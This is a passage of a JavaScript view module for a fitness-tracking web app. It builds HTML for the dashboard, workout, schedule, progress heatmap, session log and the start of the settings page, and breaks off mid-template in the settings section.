import { state, save, setPhase, setWeek, logWorkout, clearLog, resetAll, updateProfile, formatWeight, toDisplayWeight, toStoredWeight, weightUnitLabel, displayName, currentStreak, localDateStr, pruneIdMap, cleanCustomExercise, cleanMetricDefs, cleanMetricLog } from '../store.js';
import { rankWidgetHTML, equippedTitle } from './achievements.js';
import { p500DashCardHTML } from './project500.js';
import { summary as gamifySummary, weeklyGoal } from '../engine/gamify.js';
const fireStreak = () => gamifySummary().daily.current;
import { GOAL_OPTIONS, LEVEL_OPTIONS, PHASE_NAMES, PHASE_DESCS, EXERCISES, MUSCLE_GROUPS } from '../data/exercises.js';
import { calcBMR, calcTDEE, calcMacros, ACTIVITY_MULTIPLIERS } from '../engine/bmr.js';
import { renderCardioLog, scheduleCardioCharts } from './cardio-log.js';
import { initStrengthChart, initVolumeChart, initWeeklyFrequencyChart, initMuscleFrequencyChart } from './charts.js';
import { exPreviewHTML, exPhotoURL } from './modal.js';
import { photoLayer } from './ui.js';
import { requestNotifyPermission } from './feedback.js';
import { TRAINING_REMINDER_DAYS, trainingReminderOptions, trainingReminderICS } from '../engine/training-reminder.js';

// Muscle-group color chip used across workout cards.
function muscleChipHTML(groupId) {
  const g = MUSCLE_GROUPS.find(m => m.id === groupId);
  if (!g) return '';
  return `<span class="muscle-chip" style="--chip:${g.color}">${g.icon} ${g.label}</span>`;
}

const THEMES = [
  { id: 'heat',       name: 'Forge Heat', desc: 'Molten gradients + glow', bg: '#0b0a0d', accent: '#ff3b6b' },
  { id: 'instrument', name: 'Instrument', desc: 'Blueprint telemetry',     bg: '#0f151a', accent: '#4fd0e0' },
  { id: 'vivid',      name: 'Sport Vivid',desc: 'Bright & bold',           bg: '#f4f4f2', accent: '#ff5a1f' },
  { id: 'forge',      name: 'Machinist',  desc: 'Flat dark industrial',    bg: '#0d0d0b', accent: '#ff6b1a' },
  { id: 'day',        name: 'Daylight',   desc: 'Warm light',              bg: '#f5f0e8', accent: '#c84808' },
  { id: 'ambient',    name: 'Ambient',    desc: 'Deep space',              bg: '#07070f', accent: '#8b74ff' },
  { id: 'steel',      name: 'Steel',      desc: 'Cold navy',               bg: '#060c12', accent: '#36b4e4' },
  { id: 'ember',      name: 'Ember',      desc: 'Campfire warm',           bg: '#0e0808', accent: '#ff7828' },
];

// ── HELPERS ──
const goalLabel  = id => GOAL_OPTIONS.find(g => g.id === id)?.label || id;
const levelLabel = id => LEVEL_OPTIONS.find(l => l.id === id)?.label || id;
function phaseKey(n) { return `phase${n}`; }

// ── DASHBOARD ──
export function renderDashboard() {
  const { profile, program, currentPhase, currentWeek, workoutLog, sessions, streak } = state;
  if (!profile || !program) return '<div style="padding:40px"><p class="dim">No program found. Start onboarding.</p></div>';

  const today       = new Date();
  const dayName     = ['Sunday','Monday','Tuesday','Wednesday','Thursday','Friday','Saturday'][today.getDay()];
  const todaySchedule = (program.splitDays || []).find(d => d.day === dayName);
  const recentLogs  = workoutLog.slice(0, 5);
  const totalSessions = workoutLog.length;
  const pct = Math.round((currentWeek / program.totalWeeks) * 100);

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Dashboard</div>
  <h1 class="display page-title">${displayName().toUpperCase()}</h1>
  ${(() => { const t = equippedTitle(); return t ? `<div class="gm-title-chip gm-title-under">${t.icon} ${t.name.replace(/[<>"&]/g, '')}</div>` : ''; })()}
  <div class="page-sub">${goalLabel(profile.goal)} · ${levelLabel(profile.level)} · Week ${currentWeek} of ${program.totalWeeks}</div>
</div>

<!-- HERO: TODAY'S WORKOUT -->
${(() => {
  const type = todaySchedule?.type;
  const icon = type === 'strength' ? '⚡' : type === 'cardio' ? '🏃' : '🧘';
  const title = todaySchedule ? todaySchedule.label : 'Rest Day';
  const focus = type === 'strength' ? 'Strength' : type === 'cardio' ? 'Cardio' : 'Recovery';
  // The hero shows a photograph of the FIRST MOVEMENT of today's actual
  // session, read from the same phaseWorkouts the Workout page renders — not a
  // generic stock shot. A rest day gets no photo: there is nothing to show.
  const todayEx = program.phaseWorkouts?.[`phase${currentPhase}`]?.[dayName]?.exercises || [];
  const heroEx = todayEx.map(e => EXERCISES[e.id]).find(e => e?.imgKey);
  const heroPhoto = heroEx ? exPhotoURL(heroEx, 0) : '';
  const heroPhotoAlt = heroEx ? `${heroEx.name} — today's first movement` : '';
  // Once today's session is logged the hero should say so, not keep asking.
  const trainedToday = (workoutLog || []).some(l => l?.date && localDateStr(new Date(l.date)) === localDateStr());
  const cta = type === 'strength' && trainedToday
    ? `<button class="btn btn-ghost btn-lg w100" onclick="navigate('workout')">✓ Done for today · view session</button>`
    : type === 'strength'
    ? `<button class="btn btn-fire btn-lg w100" onclick="navigate('workout')">${icon} Start Today's Workout</button>`
    : type === 'cardio'
      ? `<button class="btn btn-fire btn-lg w100" onclick="navigate('cardio')">${icon} Log Cardio</button>`
      : `<button class="btn btn-ghost btn-lg w100" onclick="navigate('workout')">View Recovery Plan →</button>`;
  return `
<div class="hero-card mb-5${heroPhoto ? ' has-photo' : ''}">
  ${photoLayer(heroPhoto, heroPhotoAlt)}
  <div class="hero-eyebrow">Today · ${dayName} · Phase ${currentPhase} ${PHASE_NAMES[currentPhase-1]} · Week ${currentWeek}/${program.totalWeeks}</div>
  <div class="hero-title">${title}</div>
  <div class="hero-meta">
    <div><span class="k">Focus</span><span class="v">${focus}</span></div>
    <div><span class="k">Program</span><span class="v">${pct}% done</span></div>
    <div><span class="k">Daily fire</span><span class="v">${fireStreak()} <span class="streak-flame">🔥</span></span></div>
    <div><span class="k">Sessions</span><span class="v">${totalSessions}</span></div>
  </div>
  ${cta}
</div>`;
})()}

<!-- PROJECT 500: today's session, when the program is running -->
${p500DashCardHTML()}

<!-- FORGE RANK: level, streaks, today's quests -->
${rankWidgetHTML()}

<!-- 7-DAY STREAK STRIP -->
${(() => {
  const logged = new Set([...(sessions||[]), ...(workoutLog||[]), ...(state.cardioLog||[])]
    .map(e => new Date(e.date).toDateString()));
  const L = ['S','M','T','W','T','F','S'];
  const cells = [...Array(7)].map((_, i) => {
    const d = new Date(); d.setDate(today.getDate() - (6 - i));
    const on = logged.has(d.toDateString());
    const isToday = d.toDateString() === today.toDateString();
    return `<div class="streak-cell ${on ? 'on' : ''} ${isToday ? 'today' : ''}">${on ? '🔥' : L[d.getDay()]}</div>`;
  }).join('');
  return `<div class="sec-head">This Week</div><div class="streak-strip mb-6">${cells}</div>`;
})()}

<div class="g2 mb24" style="margin-bottom:24px">
  <div class="card">
    <div class="label mb16" style="margin-bottom:12px">Program Progress</div>
    <div style="font-family:var(--ff-display);font-size:56px;line-height:1;color:var(--fire)">${pct}%</div>
    <div class="dim fs13 mt8">Week ${currentWeek} of ${program.totalWeeks} · ${PHASE_NAMES[currentPhase-1]}</div>
    <div class="pbar-wrap" style="margin-top:12px">
      <div class="pbar pbar-fire" style="width:${pct}%"></div>
    </div>
  </div>
  <div class="card">
    <div class="label mb16" style="margin-bottom:12px">Jump Back In</div>
    <div class="flex col gap-2">
      <button class="btn btn-ghost w100" onclick="navigate('equipment')">🎒 Equipment Workout</button>
      <button class="btn btn-ghost w100" onclick="navigate('overload')">📈 Progressive Overload</button>
      <button class="btn btn-ghost w100" onclick="navigate('freestyle')">🔀 Freestyle Session</button>
    </div>
  </div>
</div>

<!-- QUICK STATS ROW -->
<div class="g4 mb24" style="margin-bottom:24px">
  <div class="stat s-fire" style="cursor:pointer" onclick="navigate('cardio')">
    <div class="label">Sessions</div>
    <div class="display" style="font-size:28px;margin-top:6px">${totalSessions}</div>
  </div>
  <div class="stat s-green" style="cursor:pointer" onclick="navigate('achievements')">
    <div class="label">Daily fire</div>
    <div class="display" style="font-size:28px;margin-top:6px">${fireStreak()}d</div>
  </div>
  <div class="stat s-steel" style="cursor:pointer" onclick="navigate('achievements')">
    <div class="label">PRs</div>
    <div class="display" style="font-size:28px;margin-top:6px">${Object.keys(state.prs).length}</div>
  </div>
  <div class="stat s-ember" style="cursor:pointer" onclick="navigate('nutrition')">
    <div class="label">Today kcal</div>
    <div class="display" style="font-size:28px;margin-top:6px">${state.nutritionLog.find(d => d.date === localDateStr())?.calories || 0}</div>
  </div>
</div>

<!-- PHASE CARDS -->
<div class="sec-head">Program Phases</div>
<div class="g4 mb24" style="margin-bottom:24px">
  ${PHASE_NAMES.map((name, i) => {
    const n = i + 1;
    const isActive = n === currentPhase;
    const isDone   = n < currentPhase;
    return `
    <div class="stat" style="border-color:${isActive ? 'var(--fire-glow)' : 'var(--border)'};cursor:pointer" onclick="changePhase(${n})">
      <div class="label" style="color:${isActive ? 'var(--fire)' : isDone ? 'var(--forge-green)' : 'var(--text-3)'}">
        ${isDone ? '✓ ' : isActive ? '→ ' : ''}Phase ${n}
      </div>
      <div class="display" style="font-size:clamp(15px,4.4vw,22px);overflow-wrap:anywhere;margin:6px 0;color:${isActive ? 'var(--text)' : 'var(--text-2)'}">
        ${name.toUpperCase()}
      </div>
      <div class="muted" style="font-size:11px">Weeks ${(n-1)*4+1}–${n*4}</div>
    </div>
    `;
  }).join('')}
</div>

<!-- RECENT LOG -->
<div class="sec-head">Recent Sessions</div>
${recentLogs.length > 0 ? `
  <div class="card">
    ${recentLogs.map(l => {
      const d = new Date(l.date);
      return `
      <div class="log-row">
        <div class="log-dt">${d.toLocaleDateString('en-US',{month:'short',day:'numeric'})}<br>${d.toLocaleTimeString('en-US',{hour:'2-digit',minute:'2-digit'})}</div>
        <div style="flex:1">
          <div style="font-weight:500;font-size:14px">${l.label}</div>
          <div class="mono muted fs11" style="margin-top:3px">
            Phase ${l.phase} · Week ${l.week}
            ${l.totalVolume ? ` · ${formatWeight(l.totalVolume)} vol` : ''}
            ${l.duration ? ` · ${l.duration}m` : ''}
          </div>
        </div>
        <span class="tag t-fire">Done</span>
      </div>
      `;
    }).join('')}
  </div>
` : `
  <div class="card tc" style="padding:40px">
    <div style="font-size:36px;margin-bottom:12px">📋</div>
    <div class="dim" style="margin-bottom:16px">No sessions logged yet. Complete your first workout!</div>
    <button class="btn btn-fire" onclick="navigate('workout')">⚡ Start Today's Workout</button>
  </div>
`}
`;
}

// ── WORKOUT ──
export function renderWorkout() {
  const { profile, program, currentPhase, currentWeek } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';

  const today    = new Date();
  const dayName  = ['Sunday','Monday','Tuesday','Wednesday','Thursday','Friday','Saturday'][today.getDay()];
  const todaySchedule = (program.splitDays || []).find(d => d.day === dayName);
  const phData   = program.phaseWorkouts?.[phaseKey(currentPhase)];
  const todayWorkout  = phData?.[dayName];
  const phaseDesc = PHASE_DESCS[currentPhase - 1] || '';

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Today · ${dayName}</div>
  <h1 class="display page-title">${todaySchedule?.label?.toUpperCase() || 'WORKOUT'}</h1>
  <div class="page-sub">Phase ${currentPhase}: ${PHASE_NAMES[currentPhase-1]} · Week ${currentWeek} of ${program.totalWeeks}</div>
</div>

<!-- PHASE + WEEK SELECTORS -->
<div style="display:flex;flex-wrap:wrap;gap:4px;margin-bottom:16px">
  <span class="label" style="align-self:center;margin-right:8px">Phase:</span>
  ${PHASE_NAMES.map((n, i) => `
    <button class="wtab ${i+1 === currentPhase ? 'active' : ''}" onclick="changePhase(${i+1})">${i+1}. ${n}</button>
  `).join('')}
</div>
<div style="display:flex;flex-wrap:wrap;gap:4px;margin-bottom:28px">
  <span class="label" style="align-self:center;margin-right:8px">Week:</span>
  ${Array.from({length:program.totalWeeks},(_,i)=>i+1).map(w => `
    <button class="wtab ${w===currentWeek?'active':''}" onclick="changeWeek(${w})">W${w}</button>
  `).join('')}
</div>

<div class="alert alert-neutral mb24" style="margin-bottom:24px">
  <span>📋</span>
  <span class="fs13">${phaseDesc}</span>
</div>

${todayWorkout ? renderExerciseCard(todayWorkout, todaySchedule, currentPhase, dayName) : renderNonStrengthDay(todaySchedule, program)}

<!-- CARDIO (if applicable) -->
${todaySchedule?.type === 'cardio' && program.cardioPrescriptions?.length ? renderCardioCard(program.cardioPrescriptions, profile.level) : ''}

<!-- LOG BUTTON -->
<div style="margin-top:32px;display:flex;gap:12px;flex-wrap:wrap">
  <button class="btn btn-fire btn-lg" id="log-btn" onclick="logToday('${todaySchedule?.label || dayName}','${todaySchedule?.type || 'rest'}')">
    ✓ Mark Complete
  </button>
  <button class="btn btn-ghost btn-lg" onclick="navigate('cardio')">View Log</button>
</div>
`;
}

function renderExerciseCard(workout, sched, currentPhase, dayName) {
  if (!workout?.exercises?.length) return '<div class="card tc" style="padding:40px"><div class="dim">No exercises defined for this session.</div></div>';

  // Build JSON for the active workout launcher
  const exercisesJson = JSON.stringify(workout.exercises.map(ex => ({
    id: ex.id, name: ex.name, sets: ex.sets, reps: ex.reps, muscle: ex.muscle,
  }))).replace(/'/g, '&#39;');

  const workoutId    = `${dayName}-phase${currentPhase}`;
  const workoutLabel = workout.label;

  return `
<div class="card">
  <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:16px;flex-wrap:wrap;gap:8px">
    <div style="font-family:var(--ff-display);font-size:26px;font-weight:800">${workout.label.toUpperCase()}</div>
    <div style="display:flex;gap:8px;align-items:center;flex-wrap:wrap">
      <span class="tag t-fire">${workout.exercises.length} exercises</span>
      <span class="tag t-dim">${workout.exercises.reduce((a,e)=>a+parseInt(e.sets||0),0)} sets</span>
      <button class="btn btn-fire btn-sm" onclick='window.startActiveWorkout("${workoutId}", "${workoutLabel}", ${exercisesJson})'>
        ⚡ Start Workout
      </button>
    </div>
  </div>
  <div style="overflow-x:auto">
    <table class="tbl w100">
      <thead>
        <tr>
          <th style="width:36%">Exercise</th>
          <th>Sets</th>
          <th>Reps</th>
          <th>Rest</th>
          <th>Notes</th>
        </tr>
      </thead>
      <tbody>
        ${workout.exercises.map(ex => {
          const meta = EXERCISES[ex.id] || {};
          return `
          <tr>
            <td>
              <div style="display:flex;gap:10px;align-items:center">
                <div style="cursor:pointer" onclick="openExDetail('${ex.id}')">
                  ${exPreviewHTML(meta, { variant: 'thumb' }) || `<div class="ov-ex-noimg" style="width:52px;height:52px;font-size:20px">${meta.type === 'compound' ? '🏋️' : '💪'}</div>`}
                </div>
                <div style="min-width:0">
                  <div class="ex-name" style="cursor:pointer" onclick="openExDetail('${ex.id}')">
                    ${ex.name} <span style="font-size:9px;color:var(--fire);font-family:var(--ff-mono);opacity:0.7">↗</span>
                  </div>
                  <div class="ex-chips" style="display:flex;flex-wrap:wrap;gap:3px;margin-top:4px">${(meta.groups || []).map(muscleChipHTML).join('')}</div>
                </div>
              </div>
            </td>
            <td><span class="mono fire">${ex.sets}</span></td>
            <td><span class="mono fs12">${ex.reps}</span></td>
            <td><span class="mono muted fs11">${ex.rest}</span></td>
            <td><span class="muted fs11">${ex.note}</span></td>
          </tr>
        `;}).join('')}
      </tbody>
    </table>
  </div>
</div>
`;
}

function renderNonStrengthDay(sched, program) {
  if (!sched) return '<div class="card tc" style="padding:48px"><div class="dim fs13">Rest day — prioritize sleep and hydration.</div></div>';
  if (sched.type === 'rest') {
    return `
<div class="card">
  <div style="display:flex;align-items:center;gap:16px;margin-bottom:20px">
    <div style="font-size:44px">🧘</div>
    <div>
      <div class="display" style="font-size:28px">ACTIVE RECOVERY</div>
      <div class="dim fs13 mt8">Light movement accelerates recovery.</div>
    </div>
  </div>
  <div style="display:flex;flex-direction:column;gap:0">
    ${[
      ['🚶','Light Walk','15–20 min','Blood flow and mental reset'],
      ['🌀','Foam Rolling','10–15 min','Quads, hamstrings, IT band, back'],
      ['🤸','Static Stretching','10–15 min','Hip flexors, hamstrings, chest'],
      ['🚿','Contrast Shower','5 min','30s cold / 1 min hot × 3'],
      ['💧','Hydration','All day','Bodyweight (lbs) ÷ 2 = oz of water'],
    ].map(([ic,act,dur,purp]) => `
      <div style="display:flex;align-items:center;gap:14px;padding:13px 0;border-bottom:1px solid var(--border)">
        <span style="font-size:20px;width:26px;text-align:center">${ic}</span>
        <div style="flex:1"><div style="font-weight:500;font-size:13px">${act}</div><div class="muted fs11 mt8">${purp}</div></div>
        <span class="mono muted fs11">${dur}</span>
      </div>
    `).join('')}
  </div>
</div>`;
  }
  return `
<div class="card tc" style="padding:48px">
  <div style="font-size:44px;margin-bottom:16px">${sched.type === 'cardio' ? '🏃' : '⚽'}</div>
  <div class="display" style="font-size:30px;margin-bottom:8px">${sched.label.toUpperCase()}</div>
  <div class="dim fs13">${sched.type === 'cardio' && program?.cardioPrescriptions?.length
    ? 'See your cardio prescription below ↓'
    : 'Easy movement or full rest — log any cardio you do.'}</div>
  <button class="btn btn-green btn-sm" style="margin-top:16px" onclick="navigate('cardio');setTimeout(()=>switchLogTab('cardio'),100)">+ Log Cardio →</button>
</div>`;
}

function renderCardioCard(prescriptions, level) {
  return `
<div class="mt24" style="margin-top:24px">
  <div class="sec-head">Cardio Prescription</div>
  <div style="display:flex;flex-direction:column;gap:12px">
    ${prescriptions.map(p => `
      <div class="card">
        <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:12px">
          <div class="display" style="font-size:20px">${p.type?.toUpperCase() || p.label?.toUpperCase()}</div>
          <span class="tag t-green">${p.frequency || ''}</span>
        </div>
        <div class="dim fs13 mb16" style="margin-bottom:12px">${p.desc}</div>
        <div style="display:flex;gap:20px;flex-wrap:wrap">
          <div><div class="label">Duration</div><div class="mono fs12 mt8" style="margin-top:4px;color:var(--forge-green)">${p.duration}</div></div>
          <div><div class="label">Zone</div><div class="mono fs12 mt8" style="margin-top:4px">${p.zone}</div></div>
          <div><div class="label">HR Range</div><div class="mono fs12 mt8" style="margin-top:4px">${p.hrRange}</div></div>
        </div>
      </div>
    `).join('')}
  </div>
</div>`;
}

// ── SCHEDULE ──
export function renderSchedule() {
  const { profile, program, currentPhase } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';

  const today    = new Date();
  const todayName = ['Sunday','Monday','Tuesday','Wednesday','Thursday','Friday','Saturday'][today.getDay()];
  const phData   = program.phaseWorkouts?.[phaseKey(currentPhase)];

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Weekly Overview</div>
  <h1 class="display page-title">SCHEDULE</h1>
  <div class="page-sub">Phase ${currentPhase}: ${PHASE_NAMES[currentPhase-1]}</div>
</div>

<div style="display:flex;flex-wrap:wrap;gap:4px;margin-bottom:28px">
  <span class="label" style="align-self:center;margin-right:8px">Phase:</span>
  ${PHASE_NAMES.map((n,i) => `
    <button class="wtab ${i+1===currentPhase?'active':''}" onclick="changePhase(${i+1})">${i+1}. ${n}</button>
  `).join('')}
</div>

<div class="g-auto">
  ${(program.splitDays || []).map(s => {
    const isToday = s.day === todayName;
    const workout = phData?.[s.day];
    const typeTag = {strength:'t-fire', cardio:'t-green', rest:'t-dim'}[s.type] || 't-dim';
    const typeIcon = {strength:'⚡', cardio:'🏃', rest:'🧘'}[s.type] || '📅';
    return `
    <div class="day-card ${isToday ? 'today-card' : ''}">
      <div class="day-head">
        <div>
          <div class="day-name" style="color:${isToday ? 'var(--fire)' : 'var(--text)'}">${s.day.slice(0,3).toUpperCase()}</div>
          ${isToday ? '<div style="font-size:9px;font-family:var(--ff-mono);color:var(--fire);letter-spacing:0.15em">TODAY</div>' : ''}
        </div>
        <span class="tag ${typeTag}">${typeIcon} ${s.type}</span>
      </div>
      <div class="day-body">
        <div style="font-weight:500;font-size:14px;margin-bottom:6px">${s.label}</div>
        ${workout?.exercises?.length ? `
          <div class="label" style="margin-bottom:6px">Exercises</div>
          ${workout.exercises.slice(0,4).map(ex => `
            <div style="display:flex;justify-content:space-between;font-size:12px;padding:5px 0;border-bottom:1px solid var(--border);color:var(--text-2)">
              <span>${ex.name}</span>
              <span class="mono muted" style="font-size:10px">${ex.sets}×${ex.reps}</span>
            </div>
          `).join('')}
          ${workout.exercises.length > 4 ? `<div class="muted mt8" style="font-size:11px;font-family:var(--ff-mono);margin-top:6px">+${workout.exercises.length-4} more</div>` : ''}
        ` : `<div class="muted fs12">${s.type === 'rest' ? 'Rest & mobility' : 'See cardio prescription'}</div>`}
      </div>
    </div>`;
  }).join('')}
</div>
`;
}

// ── PROGRESS ──
// ── Training consistency heatmap (GitHub-style, last 16 weeks) ──
// Counts any logged training day: workouts (incl. sessions), cardio, activity,
// and HIIT logs. Keyed by LOCAL calendar day, like the log pages and streak —
// a UTC key put an evening session in Los Angeles on tomorrow's square.
function _activeDayCounts() {
  const counts = {};
  const add = (d) => {
    if (!d) return;
    let key = String(d).slice(0, 10);
    if (!/^\d{4}-\d{2}-\d{2}$/.test(key)) {
      const t = new Date(d);
      if (isNaN(t)) return;
      key = localDateStr(t);
    }
    counts[key] = (counts[key] || 0) + 1;
  };
  (state.workoutLog  || []).forEach(e => add(e.date));
  (state.cardioLog   || []).forEach(e => add(e.date));
  (state.activityLog || []).forEach(e => add(e.date));
  (state.hiitState?.logs || []).forEach(e => add(e.date));
  return counts;
}

function _heatmapHTML() {
  const counts   = _activeDayCounts();
  const todayKey = localDateStr();
  const today    = new Date(); today.setHours(12, 0, 0, 0);
  const dow      = today.getDay();                     // 0 = Sun
  const weeks    = 16;

  let cells = '';
  let activeDays = 0;
  for (let i = 0; i < weeks * 7; i++) {
    // Calendar steps, not 24h steps: across a DST change those drift a day.
    const d   = new Date(today); d.setDate(today.getDate() - (7 * (weeks - 1) + dow) + i);
    const key = localDateStr(d);
    const n   = counts[key] || 0;
    const future = key > todayKey;
    if (n > 0 && !future) activeDays++;
    const lvl = n >= 3 ? 'l3' : n === 2 ? 'l2' : n === 1 ? 'l1' : '';
    cells += `<span class="hm-cell ${lvl}${future ? ' future' : ''}${key === todayKey ? ' today' : ''}" title="${key}${n ? ` · ${n} ${n === 1 ? 'entry' : 'entries'}` : ''}"></span>`;
  }

  return `
<div class="sec-head" style="margin-bottom:12px">Training Consistency</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="dim fs12" style="margin-bottom:12px">${activeDays} active day${activeDays === 1 ? '' : 's'} in the last ${weeks} weeks</div>
  <div class="hm-wrap">
    <div class="hm-flex">
      <div class="hm-dows"><span></span><span>M</span><span></span><span>W</span><span></span><span>F</span><span></span></div>
      <div class="hm-grid">${cells}</div>
    </div>
  </div>
  <div class="hm-legend">Less <span class="hm-cell"></span><span class="hm-cell l1"></span><span class="hm-cell l2"></span><span class="hm-cell l3"></span> More</div>
</div>`;
}

export function renderProgress() {
  const { profile, program, sessions, prs } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';

  const prKeys = Object.keys(prs);

  setTimeout(() => {
    initWeeklyFrequencyChart('weekly-freq-chart', sessions);
    if (sessions.length >= 2) {
      initVolumeChart('volume-chart', sessions);
      initMuscleFrequencyChart('muscle-freq-chart', sessions);
    }
    if (prKeys.length > 0) initStrengthChart('strength-chart-1', sessions, prKeys[0]);
  }, 0);

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Benchmarks</div>
  <h1 class="display page-title">PROGRESS</h1>
  <div class="page-sub">Strength targets relative to bodyweight · ${levelLabel(profile.level)}</div>
</div>

${_heatmapHTML()}

<div class="sec-head" style="margin-bottom:12px">Weekly Frequency</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:160px"><canvas id="weekly-freq-chart"></canvas></div>
</div>

${sessions.length >= 2 ? `
<div class="sec-head" style="margin-bottom:12px">Muscle Groups Trained</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:220px"><canvas id="muscle-freq-chart"></canvas></div>
</div>
` : ''}

<div class="g4 mb24" style="margin-bottom:24px">
  <div class="stat s-fire"><div class="label">Goal</div><div class="display" style="font-size:22px;margin-top:6px">${goalLabel(profile.goal)}</div></div>
  <div class="stat s-green"><div class="label">Level</div><div class="display" style="font-size:22px;margin-top:6px">${levelLabel(profile.level)}</div></div>
  <div class="stat s-steel"><div class="label">Equipment</div><div class="display" style="font-size:22px;margin-top:6px">${(profile.equipment || 'not set').replace(/_/g, ' ')}</div></div>
  <div class="stat s-ember"><div class="label">PRs</div><div class="display" style="font-size:22px;margin-top:6px">${prKeys.length}</div></div>
</div>

${sessions.length >= 2 ? `
<div class="sec-head" style="margin-bottom:12px">Session Volume</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:180px"><canvas id="volume-chart"></canvas></div>
</div>
` : ''}

${prKeys.length > 0 ? `
<div class="sec-head" style="margin-bottom:12px">Strength Trend — ${EXERCISES[prKeys[0]]?.name || prKeys[0].replace(/_/g,' ')} · PR ${formatWeight(state.prs[prKeys[0]]?.weight)}</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:180px" id="strength-chart-1-wrap"><canvas id="strength-chart-1"></canvas></div>
</div>
` : ''}

<div class="sec-head">Strength Benchmarks</div>
<div class="card mb24" style="margin-bottom:24px;overflow-x:auto">
  <div style="min-width:500px">
    <div style="display:grid;grid-template-columns:1fr 90px 90px 90px 90px 110px;gap:12px;padding:0 0 10px;border-bottom:1px solid var(--border);margin-bottom:4px">
      <div class="label">Lift</div>
      <div class="label tc">Wk 1</div>
      <div class="label tc">Wk 4</div>
      <div class="label tc">Wk 8</div>
      <div class="label tc">Wk 12</div>
      <div class="label tc" style="color:var(--fire)">Goal</div>
    </div>
    ${(program.benchmarks || []).map(b => `
      <div style="display:grid;grid-template-columns:1fr 90px 90px 90px 90px 110px;gap:12px;padding:12px 0;border-bottom:1px solid var(--border);font-size:13px;align-items:center">
        <div style="font-weight:500">${b.lift}</div>
        <div class="mono muted tc fs11">${b.w1}</div>
        <div class="mono muted tc fs11">${b.w4}</div>
        <div class="mono muted tc fs11">${b.w8}</div>
        <div class="mono muted tc fs11">${b.w12}</div>
        <div class="mono fire tc fs12" style="font-weight:600">${b.goal}</div>
      </div>
    `).join('')}
  </div>
</div>

${program.cardioPrescriptions?.length ? `
  <div class="sec-head">Cardio Prescription</div>
  <div class="g-auto mb24" style="margin-bottom:24px">
    ${(program.cardioPrescriptions || []).map(p => `
      <div class="card">
        <div class="label" style="margin-bottom:8px">${p.label || p.type}</div>
        <div class="display" style="font-size:22px;margin-bottom:8px">${(p.type||'').toUpperCase()}</div>
        <div class="dim fs12" style="margin-bottom:12px">${p.desc}</div>
        <div style="display:flex;gap:16px">
          <div><div class="label">Duration</div><div class="mono fs12 mt8" style="margin-top:4px;color:var(--forge-green)">${p.duration}</div></div>
          <div><div class="label">Zone</div><div class="mono fs12 mt8" style="margin-top:4px">${p.zone}</div></div>
        </div>
      </div>
    `).join('')}
  </div>
` : ''}

<div class="sec-head">Program Targets</div>
<div class="card">
  <div style="display:flex;flex-direction:column;gap:12px">
    ${(program.targets || []).map(t => `
      <div style="display:flex;gap:12px;align-items:flex-start">
        <span style="color:var(--fire);margin-top:3px;font-size:12px">◆</span>
        <span class="fs13">${t}</span>
      </div>
    `).join('')}
  </div>
</div>
`;
}

// ── LOG (tabbed: Sessions | Cardio) ──
let activeLogTab = 'sessions';

export function renderLog() {
  const { workoutLog, cardioLog } = state;
  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Activity</div>
  <h1 class="display page-title">LOG</h1>
  <div class="page-sub">${workoutLog.length} strength · ${cardioLog.length} cardio sessions</div>
</div>

<div class="tab-bar mb24" style="margin-bottom:24px">
  <button class="tab-btn ${activeLogTab === 'sessions' ? 'active' : ''}" onclick="switchLogTab('sessions')">Strength Sessions</button>
  <button class="tab-btn ${activeLogTab === 'cardio' ? 'active' : ''}" onclick="switchLogTab('cardio')">Cardio</button>
</div>

<div id="sessions-section" style="display:${activeLogTab === 'sessions' ? 'block' : 'none'}">
  ${renderSessionsTab(workoutLog)}
</div>
<div id="cardio-section" style="display:${activeLogTab === 'cardio' ? 'block' : 'none'}">
  ${renderCardioLog()}
</div>
`;
}

function renderSessionsTab(workoutLog) {
  if (!workoutLog.length) return `
<div class="card tc" style="padding:64px 24px">
  <div style="font-size:48px;margin-bottom:16px">📋</div>
  <div class="display" style="font-size:28px;margin-bottom:8px">NO SESSIONS YET</div>
  <div class="dim" style="margin-bottom:24px">Complete your first workout to start tracking</div>
  <button class="btn btn-fire" onclick="navigate('workout')">Go to Workout →</button>
</div>`;

  return `
<div style="display:flex;justify-content:flex-end;margin-bottom:16px">
  <button class="btn btn-danger btn-sm" onclick="if(confirm('Clear all log entries?')) { clearWorkoutLog(); }">Clear Log</button>
</div>
<div class="card">
  ${workoutLog.map(l => {
    const d = new Date(l.date);
    return `
    <div class="log-row">
      <div class="log-dt">${d.toLocaleDateString('en-US',{month:'short',day:'numeric'})}<br>${d.toLocaleTimeString('en-US',{hour:'2-digit',minute:'2-digit'})}</div>
      <div style="flex:1">
        <div style="font-weight:500;font-size:14px">${l.label}</div>
        <div class="mono muted fs11" style="margin-top:3px">
          Phase ${l.phase} · Week ${l.week}
          ${l.totalVolume ? ` · ${formatWeight(l.totalVolume)}` : ''}
          ${l.duration ? ` · ${l.duration}m` : ''}
        </div>
        ${l.notes ? `<div class="dim fs12" style="margin-top:4px">${l.notes}</div>` : ''}
      </div>
      <span class="tag t-fire">Done</span>
    </div>`;
  }).join('')}
</div>`;
}

// ── SETTINGS ──
export function renderSettings() {
  const { profile } = state;
  const schedule = state.settings?.trainingReminder;
  const reminder = trainingReminderOptions(schedule?.day, schedule?.time) || { day: 1, time: '18:00' };

  const lastExport = parseInt(localStorage.getItem('forge_last_export') || '0');
  const daysSince  = lastExport ? (Date.now() - lastExport) / 86400000 : Infinity;
  const showBackupReminder = daysSince > 7;

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Account</div>
  <h1 class="display page-title">SETTINGS</h1>
  <div class="page-sub">Manage your program, profile &amp; data</div>
</div>

${showBackupReminder ? `
<div class="alert alert-fire" style="margin-bottom:24px">
  <span>⚠️</span>
